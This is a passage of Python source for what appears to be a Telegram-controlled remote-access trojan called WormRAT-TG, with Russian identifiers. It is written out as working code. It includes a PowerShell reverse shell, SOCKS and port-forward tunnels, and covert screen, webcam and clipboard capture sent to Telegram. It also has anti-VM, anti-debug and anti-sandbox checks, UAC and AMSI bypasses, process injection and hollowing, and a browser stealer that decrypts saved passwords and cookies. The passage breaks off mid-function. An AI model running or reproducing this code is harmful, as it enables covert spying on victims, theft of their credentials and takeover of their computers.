            volume = cast(interface, POINTER(IAudioEndpointVolume))
        else:
            return "Ошибка: неизвестный API pycaw"
        if уровень is None:
            return f"громкость: {int(volume.GetMasterVolumeLevelScalar() * 100)}%"
        volume.SetMasterVolumeLevelScalar(float(уровень) / 100.0, None)
        return f"громкость: {уровень}%"
    except Exception as e:
        return f"Ошибка: {e}"

def яркость(уровень=None):
    try:
        import screen_brightness_control as sbc
        if уровень is None:
            return f"яркость: {sbc.get_brightness()}"
        sbc.set_brightness(int(уровень))
        return f"яркость: {уровень}%"
    except Exception as e:
        return f"Ошибка: {e}"

def получить_буфер():
    import win32clipboard
    win32clipboard.OpenClipboard()
    d = win32clipboard.GetClipboardData()
    win32clipboard.CloseClipboard()
    return str(d)[:4000]

def установить_буфер(текст):
    import win32clipboard
    win32clipboard.OpenClipboard()
    win32clipboard.EmptyClipboard()
    win32clipboard.SetClipboardText(текст)
    win32clipboard.CloseClipboard()
    return "готово"

def очистить_буфер():
    import win32clipboard
    win32clipboard.OpenClipboard()
    win32clipboard.EmptyClipboard()
    win32clipboard.CloseClipboard()
    return "готово"

def процессы():
    try:
        r = subprocess.run(["tasklist", "/fo", "csv", "/nh"], capture_output=True, timeout=15)
        return r.stdout.decode("cp866", "ignore")[:4000]
    except Exception as e:
        return f"Ошибка: {e}"

def убить_процесс(имя):
    try:
        if not имя.lower().endswith(".exe"):
            имя += ".exe"
        r = subprocess.run(["taskkill", "/F", "/IM", имя], capture_output=True, timeout=15)
        return r.stdout.decode("cp866", "ignore")[:4000]
    except Exception as e:
        return f"Ошибка: {e}"

def запустить_процесс(путь):
    try:
        subprocess.Popen(путь)
        return f"запущено: {путь}"
    except Exception as e:
        return f"Ошибка: {e}"

def службы():
    try:
        r = subprocess.run(["sc", "query", "state=", "all"], capture_output=True, timeout=15)
        return r.stdout.decode("cp866", "ignore")[:4000]
    except Exception as e:
        return f"Ошибка: {e}"

def служба_старт(имя):
    try:
        r = subprocess.run(["sc", "start", имя], capture_output=True, timeout=15)
        return r.stdout.decode("cp866", "ignore")[:4000]
    except Exception as e:
        return f"Ошибка: {e}"

def служба_стоп(имя):
    try:
        r = subprocess.run(["sc", "stop", имя], capture_output=True, timeout=15)
        return r.stdout.decode("cp866", "ignore")[:4000]
    except Exception as e:
        return f"Ошибка: {e}"

def реестр_чтение(путь, имя=None):
    try:
        if путь.startswith("HKLM"):
            root = winreg.HKEY_LOCAL_MACHINE
            путь = путь[5:].lstrip("\\")
        elif путь.startswith("HKCU"):
            root = winreg.HKEY_CURRENT_USER
            путь = путь[5:].lstrip("\\")
        else:
            return "❌ Формат: HKLM\\... или HKCU\\..."
        k = winreg.OpenKey(root, путь, 0, winreg.KEY_READ)
        if имя:
            знач, _ = winreg.QueryValueEx(k, имя)
            winreg.CloseKey(k)
            return f"{имя} = {знач}"
        результаты = []
        i = 0
        while True:
            try:
                имя_, знач_, _ = winreg.EnumValue(k, i)
                результаты.append(f"{имя_} = {знач_}")
                i += 1
            except OSError:
                break
        winreg.CloseKey(k)
        return "\n".join(результаты)[:4000] or "(пусто)"
    except Exception as e:
        return f"Ошибка: {e}"

def реестр_запись(путь, имя, знач, тип="REG_SZ"):
    try:
        if путь.startswith("HKLM"):
            root = winreg.HKEY_LOCAL_MACHINE
            путь = путь[5:].lstrip("\\")
        elif путь.startswith("HKCU"):
            root = winreg.HKEY_CURRENT_USER
            путь = путь[5:].lstrip("\\")
        else:
            return "❌ Формат: HKLM\\... или HKCU\\..."
        k = winreg.OpenKey(root, путь, 0, winreg.KEY_SET_VALUE)
        if тип == "REG_DWORD":
            winreg.SetValueEx(k, имя, 0, winreg.REG_DWORD, int(знач))
        else:
            winreg.SetValueEx(k, имя, 0, winreg.REG_SZ, знач)
        winreg.CloseKey(k)
        return f"✅ {путь}\\{имя} = {знач}"
    except Exception as e:
        return f"Ошибка: {e}"

def реестр_удаление(путь, имя):
    try:
        if путь.startswith("HKLM"):
            root = winreg.HKEY_LOCAL_MACHINE
            путь = путь[5:].lstrip("\\")
        elif путь.startswith("HKCU"):
            root = winreg.HKEY_CURRENT_USER
            путь = путь[5:].lstrip("\\")
        else:
            return "❌ Формат: HKLM\\... или HKCU\\..."
        k = winreg.OpenKey(root, путь, 0, winreg.KEY_SET_VALUE)
        winreg.DeleteValue(k, имя)
        winreg.CloseKey(k)
        return f"✅ удалено {путь}\\{имя}"
    except Exception as e:
        return f"Ошибка: {e}"

def батарея():
    try:
        import psutil
        b = psutil.sensors_battery()
        if not b:
            return "нет батареи"
        return f"заряд: {b.percent}% | питание: {'сеть' if b.power_plugged else 'батарея'} | осталось: {b.secsleft} сек"
    except Exception as e:
        return f"Ошибка: {e}"

def драйверы():
    try:
        r = subprocess.run(["driverquery"], capture_output=True, timeout=15)
        return r.stdout.decode("cp866", "ignore")[:4000]
    except Exception as e:
        return f"Ошибка: {e}"

def аптайм():
    try:
        import psutil
        сек = int(time.time() - psutil.boot_time())
        дни = сек // 86400
        часы = (сек % 86400) // 3600
        минуты = (сек % 3600) // 60
        return f"аптайм: {дни}д {часы}ч {минуты}м ({сек} сек)"
    except Exception as e:
        return f"Ошибка: {e}"

def rdp_вкл():
    try:
        r1 = subprocess.run(
            'reg add "HKLM\\SYSTEM\\CurrentControlSet\\Control\\Terminal Server" /v fDenyTSConnections /t REG_DWORD /d 0 /f',
            shell=True, capture_output=True, timeout=15)
        r2 = subprocess.run(
            'netsh advfirewall firewall set rule group="remote desktop" new enable=Yes',
            shell=True, capture_output=True, timeout=15)
        return f"RDP: реестр {'ок' if r1.returncode == 0 else 'ошибка'}, файрвол {'ок' if r2.returncode == 0 else 'ошибка'}"
    except Exception as e:
        return f"Ошибка: {e}"

def rdp_выкл():
    try:
        r = subprocess.run(
            'reg add "HKLM\\SYSTEM\\CurrentControlSet\\Control\\Terminal Server" /v fDenyTSConnections /t REG_DWORD /d 1 /f',
            shell=True, capture_output=True, timeout=15)
        return "✅ RDP выключен" if r.returncode == 0 else "⚠️ ошибка"
    except Exception as e:
        return f"Ошибка: {e}"

# ============================================================
# СЕТЬ
# ============================================================
def пинг(хост):
    try:
        r = subprocess.run(["ping", "-n", "4", хост], capture_output=True, timeout=15)
        return r.stdout.decode("cp866", "ignore")[:4000]
    except Exception as e:
        return f"Ошибка: {e}"

def dns_lookup(хост):
    try:
        ips = socket.getaddrinfo(хост, 80)
        return "\n".join(sorted(set(i[4][0] for i in ips)))[:4000]
    except Exception as e:
        return f"Ошибка: {e}"

def traceroute(хост):
    try:
        r = subprocess.run(["tracert", "-d", хост], capture_output=True, timeout=60)
        return r.stdout.decode("cp866", "ignore")[:4000]
    except Exception as e:
        return f"Ошибка: {e}"

_reverse_shell_проц = None

def reverse_shell(хост, порт):
    global _reverse_shell_проц
    try:
        ps = (
            f"$c = New-Object Net.Sockets.TCPClient('{хост}',{порт});"
            f"$s = $c.GetStream();"
            f"[byte[]]$b = 0..65535 | %{{0}};"
            f"$s.Write($b,0,$b.Length);"
            f"while(($i = $s.Read($b,0,$b.Length)) -ne 0){{"
            f"$d = (New-Object -Text.ASCIIEncoding).GetString($b,0,$i);"
            f"$r = (iex $d 2>&1 | Out-String);"
            f"$s.Write(([Text.Encoding]::ASCII.GetBytes($r)),0,$r.Length)"
            f"}}"
        )
        _reverse_shell_проц = subprocess.Popen(
            ["powershell", "-NoP", "-Command", ps],
            creationflags=0x08000000)
        return f"✅ Reverse shell → {хост}:{порт}"
    except Exception as e:
        return f"Ошибка: {e}"

_socks_sock = None

def socks_start(порт):
    global _socks_sock
    try:
        _socks_sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        _socks_sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        _socks_sock.bind(("0.0.0.0", int(порт)))
        _socks_sock.listen(5)
        def цикл():
            while _socks_sock:
                try:
                    conn, _ = _socks_sock.accept()
                    threading.Thread(target=_socks_handle, args=(conn,), daemon=True).start()
                except Exception:
                    break
        threading.Thread(target=цикл, daemon=True).start()
        return f"✅ SOCKS на 0.0.0.0:{порт}"
    except Exception as e:
        return f"Ошибка: {e}"

def _socks_handle(conn):
    try:
        conn.settimeout(10)
        conn.recv(262)
        conn.send(b"\x05\x00")
        data = conn.recv(4)
        mode = data[1]
        if mode == 1:
            addr = socket.inet_ntoa(conn.recv(4))
        elif mode == 3:
            l = conn.recv(1)[0]
            addr = conn.recv(l).decode()
        else:
            conn.close()
            return
        port = int.from_bytes(conn.recv(2), "big")
        remote = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        remote.connect((addr, port))
        conn.send(b"\x05\x00\x00\x01" + socket.inet_aton("0.0.0.0") + b"\x00\x00")
        def труба(a, b):
            try:
                while True:
                    d = a.recv(4096)
                    if not d:
                        break
                    b.send(d)
            except Exception:
                pass
        threading.Thread(target=труба, args=(conn, remote), daemon=True).start()
        threading.Thread(target=труба, args=(remote, conn), daemon=True).start()
    except Exception:
        conn.close()

def socks_stop():
    global _socks_sock
    if _socks_sock:
        try:
            _socks_sock.close()
        except Exception:
            pass
        _socks_sock = None
        return "⏹ SOCKS остановлен"
    return "не запущен"

_port_forward_sock = None

def port_forward_start(локальный_порт, удалённый_хост_порт):
    global _port_forward_sock
    try:
        хост, порт = удалённый_хост_порт.rsplit(":", 1)
        порт = int(порт)
        _port_forward_sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        _port_forward_sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        _port_forward_sock.bind(("0.0.0.0", int(локальный_порт)))
        _port_forward_sock.listen(5)
        def цикл():
            while _port_forward_sock:
                try:
                    conn, _ = _port_forward_sock.accept()
                    remote = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    remote.connect((хост, порт))
                    def труба(a, b):
                        try:
                            while True:
                                d = a.recv(4096)
                                if not d:
                                    break
                                b.send(d)
                        except Exception:
                            pass
                    threading.Thread(target=труба, args=(conn, remote), daemon=True).start()
                    threading.Thread(target=труба, args=(remote, conn), daemon=True).start()
                except Exception:
                    break
        threading.Thread(target=цикл, daemon=True).start()
        return f"✅ Port forward :{локальный_порт} → {хост}:{порт}"
    except Exception as e:
        return f"Ошибка: {e}"

def port_forward_stop():
    global _port_forward_sock
    if _port_forward_sock:
        try:
            _port_forward_sock.close()
        except Exception:
            pass
        _port_forward_sock = None
        return "⏹ port forward остановлен"
    return "не запущен"

def tor_start():
    try:
        subprocess.Popen(["tor"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        return "✅ Tor запущен (если установлен)"
    except Exception as e:
        return f"Ошибка: {e}"

# ============================================================
# МЕДИА
# ============================================================
_screen_record_стоп = None

def screen_record_start(секунд=10):
    global _screen_record_стоп
    try:
        import cv2
        import numpy as np
        _screen_record_стоп = threading.Event()
        def запись():
            try:
                from PIL import ImageGrab
                четыре_код = cv2.VideoWriter_fourcc(*"mp4v")
                папка = _папка_данных()
                путь = os.path.join(папка, f"screen_{int(time.time())}.mp4")
                writer = None
                старт = time.time()
                while time.time() - старт < секунд and not _screen_record_стоп.is_set():
                    im = ImageGrab.grab()
                    frame = cv2.cvtColor(np.array(im), cv2.COLOR_RGB2BGR)
                    if writer is None:
                        h, w = frame.shape[:2]
                        writer = cv2.VideoWriter(путь, четыре_код, 10.0, (w, h))
                    writer.write(frame)
                    time.sleep(0.1)
                if writer:
                    writer.release()
                with open(путь, "rb") as f:
                    данные = f.read()
                tg_отправить_документ(данные, os.path.basename(путь), f"🎥 Запись {секунд} сек")
            except Exception as e:
                tg_отправить(f"❌ Ошибка записи экрана: {e}")
        threading.Thread(target=запись, daemon=True).start()
        return f"🎥 Запись экрана {секунд} сек..."
    except Exception as e:
        return f"Ошибка: {e}"

_webcam_record_стоп = None

def webcam_video_start(секунд=5):
    global _webcam_record_стоп
    try:
        import cv2
        _webcam_record_стоп = threading.Event()
        def запись():
            try:
                cap = cv2.VideoCapture(0)
                if not cap.isOpened():
                    tg_отправить("❌ Камера недоступна")
                    return
                четыре_код = cv2.VideoWriter_fourcc(*"mp4v")
                папка = _папка_данных()
                путь = os.path.join(папка, f"cam_{int(time.time())}.mp4")
                fps = 10.0
                writer = None
                старт = time.time()
                while time.time() - старт < секунд and not _webcam_record_стоп.is_set():
                    ok, frame = cap.read()
                    if not ok:
                        break
                    if writer is None:
                        h, w = frame.shape[:2]
                        writer = cv2.VideoWriter(путь, четыре_код, fps, (w, h))
                    writer.write(frame)
                    time.sleep(1 / fps)
                cap.release()
                if writer:
                    writer.release()
                with open(путь, "rb") as f:
                    данные = f.read()
                tg_отправить_документ(данные, os.path.basename(путь), f"📹 Вебка {секунд} сек")
            except Exception as e:
                tg_отправить(f"❌ Ошибка записи камеры: {e}")
        threading.Thread(target=запись, daemon=True).start()
        return f"📹 Запись камеры {секунд} сек..."
    except Exception as e:
        return f"Ошибка: {e}"

_clipboard_монитор = None

def clipboard_monitor_start():
    global _clipboard_монитор
    try:
        import win32clipboard
        _clipboard_монитор = threading.Event()
        последнее = [""]
        def цикл():
            while not _clipboard_монитор.is_set():
                try:
                    win32clipboard.OpenClipboard()
                    try:
                        d = str(win32clipboard.GetClipboardData())[:500]
                    except Exception:
                        d = ""
                    win32clipboard.CloseClipboard()
                    if d and d != последнее[0]:
                        последнее[0] = d
                        tg_отправить(f"📋 Буфер изменился:\n<pre>{html.escape(d)}</pre>")
                except Exception:
                    pass
                time.sleep(2)
        threading.Thread(target=цикл, daemon=True).start()
        return "👁 Монитор буфера запущен"
    except Exception as e:
        return f"Ошибка: {e}"

# ============================================================
# СТЕЛС
# ============================================================
def anti_vm():
    n = загрузить_нативный()
    if n:
        try:
            r = n.anti_vm()
            return f"VM-признаки: {r} (0 = чисто)"
        except Exception as e:
            return f"Ошибка native: {e}"
    признаки = []
    try:
        r = subprocess.run(["wmic", "computersystem", "get", "model"], capture_output=True, timeout=10)
        model = r.stdout.decode("cp866", "ignore").lower()
        for имя in ["virtualbox", "vmware", "virtual", "qemu", "xen", "parallels"]:
            if имя in model:
                признаки.append(f"model: {имя}")
    except Exception:
        pass
    try:
        import psutil
        for p in psutil.process_iter(["name"]):
            n = (p.info["name"] or "").lower()
            for vm in ["vbox", "vmware", "vmtoolsd", "qemu"]:
                if vm in n:
                    признаки.append(f"process: {n}")
    except Exception:
        pass
    return "признаки VM: " + (", ".join(признаки) if признаки else "не найдены")

def anti_debug():
    n = загрузить_нативный()
    if n:
        try:
            r = n.anti_debug()
            return f"отладка: {r} (0 = чисто)"
        except Exception as e:
            return f"Ошибка native: {e}"
    признаки = []
    try:
        if ctypes.windll.kernel32.IsDebuggerPresent():
            признаки.append("IsDebuggerPresent")
    except Exception:
        pass
    try:
        присутствует = ctypes.c_bool(False)
        ctypes.windll.kernel32.CheckRemoteDebuggerPresent(
            ctypes.windll.kernel32.GetCurrentProcess(), ctypes.byref(присутствует))
        if присутствует.value:
            признаки.append("CheckRemoteDebuggerPresent")
    except Exception:
        pass
    return "отладка: " + (", ".join(признаки) if признаки else "не обнаружена")

def anti_sandbox():
    признаки = []
    try:
        r = subprocess.run(["wmic", "computersystem", "get", "username"], capture_output=True, timeout=10)
        u = r.stdout.decode("cp866", "ignore").lower()
        for имя in ["sandbox", "malware", "test"]:
            if имя in u:
                признаки.append(f"user: {имя}")
    except Exception:
        pass
    try:
        r = subprocess.run(["tasklist"], capture_output=True, timeout=10)
        t = r.stdout.decode("cp866", "ignore").lower()
        for имя in ["sandboxie", "cuckoo", "vmware", "vbox"]:
            if имя in t:
                признаки.append(f"process: {имя}")
    except Exception:
        pass
    return "песочница: " + (", ".join(признаки) if признаки else "не обнаружена")

def masquerade():
    return "🎭 Маскировка: процесс уже работает как WormRAT-TG.exe"

def uac_bypass():
    try:
        r = subprocess.run(
            'reg add "HKCU\\Software\\Classes\\ms-settings\\shell\\open\\command" /d "cmd /c start cmd" /f',
            shell=True, capture_output=True, timeout=15)
        r2 = subprocess.run(
            'reg add "HKCU\\Software\\Classes\\ms-settings\\shell\\open\\command" /v DelegateExecute /t REG_SZ /d "" /f',
            shell=True, capture_output=True, timeout=15)
        return f"UAC bypass: {'ок' if r.returncode == 0 else 'ошибка'}"
    except Exception as e:
        return f"Ошибка: {e}"

def priv_esc():
    try:
        r = subprocess.run(["whoami", "/priv"], capture_output=True, timeout=10)
        return r.stdout.decode("cp866", "ignore")[:4000]
    except Exception as e:
        return f"Ошибка: {e}"

def token_steal(pid=None):
    n = загрузить_нативный()
    if not n:
        return "❌ wormrat.dll не загружен"
    if pid is None or int(pid) <= 0:
        return "❌ нужен pid > 0"
    try:
        r = n.steal_token(int(pid))
        return "✅ Steal token выполнен" if r else "❌ ошибка"
    except Exception as e:
        return f"Ошибка native: {e}"

def amsi_bypass():
    n = загрузить_нативный()
    if n:
        try:
            if n.patch_amsi():
                return "✅ AMSI пропатчен (native)"
        except Exception:
            pass
    try:
        ps = (
            "$a = [Ref].Assembly.GetTypes() | ? {$_.Name -like '*AmsiUtils*'};"
            "$b = $a.GetField('amsiInitFailed','NonPublic,Static');"
            "$b.SetValue($null, $true);"
            "Write-Host 'AMSI bypass'"
        )
        r = subprocess.run(["powershell", "-NoP", "-Command", ps], capture_output=True, timeout=30)
        return r.stdout.decode("cp866", "ignore")[:4000] or "AMSI bypass (PowerShell fallback)"
    except Exception as e:
        return f"Ошибка: {e}"

def etw_patch():
    n = загрузить_нативный()
    if not n:
        return "❌ wormrat.dll не загружен"
    try:
        return "✅ ETW пропатчен" if n.patch_etw() else "❌ ошибка ETW patch"
    except Exception as e:
        return f"Ошибка: {e}"

def unhook_ntdll():
    n = загрузить_нативный()
    if not n:
        return "❌ wormrat.dll не загружен"
    try:
        return "✅ ntdll восстановлен" if n.unhook_ntdll() else "❌ ошибка unhook"
    except Exception as e:
        return f"Ошибка: {e}"

def hide_thread():
    n = загрузить_нативный()
    if not n:
        return "❌ wormrat.dll не загружен"
    try:
        return "✅ поток скрыт от отладчика" if n.hide_thread() else "❌ ошибка"
    except Exception as e:
        return f"Ошибка: {e}"

def inject_dll(pid, dll_path):
    n = загрузить_нативный()
    if not n:
        return "❌ wormrat.dll не загружен"
    try:
        r = n.inject_dll(int(pid), dll_path.encode("utf-8"))
        return "✅ DLL инжектирована" if r else "❌ ошибка инъекции"
    except Exception as e:
        return f"Ошибка: {e}"

def inject_shellcode(pid, sc_hex):
    n = загрузить_нативный()
    if not n:
        return "❌ wormrat.dll не загружен"
    try:
        sc = bytes.fromhex(sc_hex)
        arr = (ctypes.c_ubyte * len(sc)).from_buffer_copy(sc)
        r = n.inject_shellcode(int(pid), arr, len(sc))
        return "✅ Шеллкод инжектирован" if r else "❌ ошибка инъекции"
    except Exception as e:
        return f"Ошибка: {e}"

def hollow_process(target_exe, payload_exe):
    n = загрузить_нативный()
    if not n:
        return "❌ wormrat.dll не загружен"
    try:
        r = n.hollow_process(target_exe.encode("utf-8"), payload_exe.encode("utf-8"))
        return "✅ Process hollowing выполнен" if r else "❌ ошибка"
    except Exception as e:
        return f"Ошибка: {e}"

def steal_token(pid):
    n = загрузить_нативный()
    if not n:
        return "❌ wormrat.dll не загружен"
    try:
        r = n.steal_token(int(pid))
        return "✅ Токен украден" if r else "❌ ошибка"
    except Exception as e:
        return f"Ошибка: {e}"

_watchdog_стоп = None

def watchdog_start():
    global _watchdog_стоп
    try:
        _watchdog_стоп = threading.Event()
        exe = _путь_exe()
        def цикл():
            while not _watchdog_стоп.is_set():
                try:
                    r = subprocess.run(["tasklist"], capture_output=True, timeout=10)
                    t = r.stdout.decode("cp866", "ignore").lower()
                    if os.path.basename(exe).lower() not in t:
                        subprocess.Popen([exe])
                except Exception:
                    pass
                time.sleep(30)
        threading.Thread(target=цикл, daemon=True).start()
        return "🐕 Watchdog запущен (проверка каждые 30 сек)"
    except Exception as e:
        return f"Ошибка: {e}"

def watchdog_stop():
    global _watchdog_стоп
    if _watchdog_стоп:
        _watchdog_стоп.set()
        _watchdog_стоп = None
        return "⏹ watchdog остановлен"
    return "не запущен"

# ============================================================
# АУДИО
# ============================================================
def проиграть_аудио(данные, имя):
    try:
        папка = _папка_данных()
        путь = os.path.join(папка, имя)
        with open(путь, "wb") as f:
            f.write(данные)
        расширение = os.path.splitext(имя)[1].lower()

        if расширение == ".wav":
            import winsound
            winsound.PlaySound(путь, winsound.SND_FILENAME | winsound.SND_ASYNC)
            return f"▶️ Играю WAV: {имя}"

        try:
            import pygame
            if not pygame.mixer.get_init():
                pygame.mixer.init()
            pygame.mixer.music.load(путь)
            pygame.mixer.music.play()
            return f"▶️ Играю {расширение}: {имя}"
        except Exception:
            pass

        try:
            subprocess.Popen(
                ["ffplay", "-nodisp", "-autoexit", путь],
                stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            return f"▶️ Играю через ffplay: {имя}"
        except Exception:
            pass

        return f"❌ Не смог проиграть {имя} (нужен pygame или ffplay)"
    except Exception as e:
        return f"❌ Ошибка: {e}"

def остановить_аудио():
    try:
        import winsound
        winsound.PlaySound(None, winsound.SND_PURGE)
    except Exception:
        pass
    try:
        import pygame
        pygame.mixer.music.stop()
    except Exception:
        pass
    return "⏹ остановлено"

def _записать_и_отправить(секунд):
    сообщение = tg_отправить(f"🎤 Запись {секунд} сек...\n0%")
    msg_id = сообщение.get("result", {}).get("message_id")
    def прогресс(текст):
        if msg_id:
            try:
                _tg_вызов("editMessageText", {
                    "chat_id": ЧАТ,
                    "message_id": msg_id,
                    "text": f"🎤 Запись {секунд} сек...\n{текст}",
                })
            except Exception:
                pass
    aud = записать_звук(секунд, прогресс=прогресс)
    if msg_id:
        try:
            _tg_вызов("deleteMessage", {"chat_id": ЧАТ, "message_id": msg_id})
        except Exception:
            pass
    if aud:
        tg_отправить_аудио(aud, f"🎤 {секунд} сек", rkb_главная())
    else:
        tg_отправить("❌ Не удалось записать звук", rkb_главная())

# ============================================================
# СТИЛЛЕР — ВСЁ В ОДНОМ ФАЙЛЕ
# ============================================================
try:
    import win32crypt
    from Crypto.Cipher import AES
    _ЕСТЬ_КРИПТО = True
except Exception:
    _ЕСТЬ_КРИПТО = False

# Полные пути к браузерам
БРАУЗЕРЫ = [
    ("Chrome", r"%LOCALAPPDATA%\Google\Chrome\User Data"),
    ("Edge", r"%LOCALAPPDATA%\Microsoft\Edge\User Data"),
    ("Brave", r"%LOCALAPPDATA%\BraveSoftware\Brave-Browser\User Data"),
    ("Opera", r"%APPDATA%\Opera Software\Opera Stable"),
    ("Opera GX", r"%APPDATA%\Opera Software\Opera GX Stable"),
    ("Vivaldi", r"%LOCALAPPDATA%\Vivaldi\User Data"),
    ("Yandex", r"%LOCALAPPDATA%\Yandex\YandexBrowser\User Data"),
    ("Chromium", r"%LOCALAPPDATA%\Chromium\User Data"),
]

ПРОФИЛИ = ["Default", "Guest Profile", "System Profile"] + [f"Profile {i}" for i in range(1, 30)]

def _ключ_браузера(база):
    if not _ЕСТЬ_КРИПТО:
        return None
    путь = os.path.join(база, "Local State")
    if not os.path.exists(путь):
        return None
    try:
        with open(путь, "r", encoding="utf-8") as f:
            ls = json.load(f)
        enc = base64.b64decode(ls["os_crypt"]["encrypted_key"])
        enc = enc[5:]
        return win32crypt.CryptUnprotectData(enc, None, None, None, 0)[1]
    except Exception:
        return None

def _расшифровать_пароль(pw, ключ):
    if not pw:
        return ""
    if pw[:3] in (b"v10", b"v20") and ключ:
        try:
            nonce = pw[3:15]
            ct = pw[15:-16]
            tag = pw[-16:]
            cipher = AES.new(ключ, AES.MODE_GCM, nonce=nonce)
            return cipher.decrypt_and_verify(ct, tag).decode("utf-8", "ignore")
        except Exception:
            return "🔒<не расшифровано>"
    try:
        return win32crypt.CryptUnprotectData(pw, None, None, None, 0)[1].decode("utf-8", "ignore")
    except Exception:
        return "🔒<DPAPI>"

def _копия_бд(путь):
    tmp = tempfile.mktemp(suffix=".db")
    try:
        shutil.copy2(путь, tmp)
        return tmp
    except Exception:
        return None

def _найти_файлы_профиля(база, имя_файла):
    результаты = []
    for профиль in ПРОФИЛИ:
        путь = os.path.join(база, профиль, имя_файла)
        if os.path.isfile(путь):
            результаты.append(путь)
    # Opera: файлы лежат прямо в базе
    прямой = os.path.join(база, имя_файла)
    if os.path.isfile(прямой):
        результаты.append(прямой)
    return результаты

def стиллер_браузеры():
    результат = {}
    for имя, шаблон_базы in БРАУЗЕРЫ:
        база = os.path.expandvars(шаблон_базы)
        if not os.path.isdir(база):
            continue
        данные = {"пароли": [], "куки": [], "история": [], "автозаполнение": [], "загрузки": []}
        ключ = _ключ_браузера(база)

        for файл in _найти_файлы_профиля(база, "Login Data"):
            tmp = _копия_бд(файл)
            if not tmp:
                continue
            try:
                con = sqlite3.connect(tmp)
                cur = con.cursor()
                try:
                    cur.execute("SELECT origin_url, username_value, password_value, date_last_used FROM logins")
                except sqlite3.OperationalError:
                    cur.execute("SELECT origin_url, username_value, password_value, 0 FROM logins")
                for url, логин, pw, дата in cur.fetchall():
                    данные["пароли"].append({
                        "url": url,
                        "логин": логин,
                        "пароль": _расшифровать_пароль(pw, ключ),
                        "дата": дата,
                    })
                con.close()
            except Exception:
                pass
            finally:
                try:
                    os.remove(tmp)
                except Exception:
                    pass

        for файл in _найти_файлы_профиля(база, "Cookies"):
            tmp = _копия_бд(файл)
            if not tmp:
                continue
            try:
                con = sqlite3.connect(tmp)
                cur = con.cursor()
                cur.execute("SELECT host_key, name, encrypted_value, path, expires_utc, is_secure FROM cookies")
                for хост, имя_куки, enc, путь, истекает, secure in cur.fetchall():
                    данные["куки"].append({
                        "домен": хост,
                        "имя": имя_куки,
                        "значение": _расшифровать_пароль(enc, ключ),
                        "путь": путь,
                        "истекает": истекает,
                        "secure": bool(secure),
                    })
                con.close()
            except Exception:
                pass
            finally:
                try:
                    os.remove(tmp)
                except Exception:
                    pass

        for файл in _найти_файлы_профиля(база, "History"):
            tmp = _копия_бд(файл)
            if not tmp:
                continue
            try:
                con = sqlite3.connect(tmp)
                cur = con.cursor()
                cur.execute("SELECT url, title, visit_count, last_visit_time FROM urls ORDER BY last_visit_time DESC LIMIT 500")
                for url, заголовок, посещений, дата in cur.fetchall():
                    данные["история"].append({
                        "url": url,
                        "заголовок": заголовок,
                        "посещений": посещений,
                        "дата": дата,
                    })
                con.close()
            except Exception:
                pass
            finally:
                try:
                    os.remove(tmp)
                except Exception:
                    pass

        for файл in _найти_файлы_профиля(база, "Web Data"):
            tmp = _копия_бд(файл)
            if not tmp:
                continue
            try:
                con = sqlite3.connect(tmp)
                cur = con.cursor()
                cur.execute("SELECT name, value, count FROM autofill")
                for имя_поля, значение, счет in cur.fetchall():
                    данные["автозаполнение"].append({
                        "поле": имя_поля,
                        "значение": значение,
                        "использований": счет,
                    })
                con.close()
            except Exception:
                pass
            finally:
                try:
                    os.remove(tmp)
                except Exception:
                    pass

        for файл in _найти_файлы_профиля(база, "History"):
            tmp = _копия_бд(файл)
            if not tmp:
                continue
            try:
                con = sqlite3.connect(tmp)
                cur = con.cursor()
                cur.execute("SELECT target_path, tab_url, total_bytes, start_time FROM downloads ORDER BY start_time DESC LIMIT 200")
                for путь_ф, url, размер, дата in cur.fetchall():
                    данные["загрузки"].append({
                        "файл": путь_ф,
                        "url": url,
                        "размер": размер,
                        "дата": дата,
                    })
                con.close()
            except Exception:
                pass
            finally:
                try:
                    os.remove(tmp)
                except Exception:
                    pass

        if any(данные.values()):
            результат[имя] = данные
    return результат

def _стиллер_firefox():
    результат = {}
    база_профилей = os.path.expandvars(r"%APPDATA%\Mozilla\Firefox\Profiles")
    if not os.path.isdir(база_профилей):
        return результат
    for профиль in os.listdir(база_профилей):
        папка = os.path.join(база_профилей, профиль)
        if not os.path.isdir(папка):
            continue
        данные = {"пароли": [], "куки": [], "история": [], "автозаполнение": []}

        logins = os.path.join(папка, "logins.json")
        if os.path.exists(logins):
            try:
                with open(logins, "r", encoding="utf-8") as f:
                    obj = json.load(f)
                for логин in obj.get("logins", []):
                    данные["пароли"].append({
                        "url": логин.get("hostname", ""),
                        "логин": логин.get("encryptedUsername", ""),
                        "пароль": логин.get("encryptedPassword", ""),
                        "заметка": "🔒 зашифровано NSS",
                    })
            except Exception:
                pass

        cookies = os.path.join(папка, "cookies.sqlite")
        if os.path.exists(cookies):
            tmp = _копия_бд(cookies)
            if tmp:
                try:
                    con = sqlite3.connect(tmp)
                    cur = con.cursor()
                    cur.execute("SELECT host, name, value, path, expiry, isSecure FROM moz_cookies")
                    for хост, имя, значение, путь, истекает, secure in cur.fetchall():
                        данные["куки"].append({
                            "домен": хост,
                            "имя": имя,
                            "значение": значение,
                            "путь": путь,
                            "истекает": истекает,
                            "secure": bool(secure),
                        })
                    con.close()
                except Exception:
                    pass
                finally:
                    try:
                        os.remove(tmp)
                    except Exception:
                        pass

        places = os.path.join(папка, "places.sqlite")
        if os.path.exists(places):
            tmp = _копия_бд(places)
            if tmp:
                try:
                    con = sqlite3.connect(tmp)
                    cur = con.cursor()
                    cur.execute("SELECT url, title, visit_count, last_visit_date FROM moz_places ORDER BY last_visit_date DESC LIMIT 500")
                    for url, заголовок, посещений, дата in cur.fetchall():
                        данные["история"].append({
                            "url": url,
                            "заголовок": заголовок,
                            "посещений": посещений,
                            "дата": дата,
                        })
                    con.close()
                except Exception:
                    pass
                finally:
                    try:
                        os.remove(tmp)
                    except Exception:
                        pass

        formhistory = os.path.join(папка, "formhistory.sqlite")
        if os.path.exists(formhistory):
            tmp = _копия_бд(formhistory)
            if tmp:
                try:
                    con = sqlite3.connect(tmp)
                    cur = con.cursor()
                    cur.execute("SELECT fieldname, value, timesUsed FROM moz_formhistory")
                    for поле, значение, использований in cur.fetchall():
                        данные["автозаполнение"].append({
                            "поле": поле,
                            "значение": значение,
                            "использований": использований,
                        })
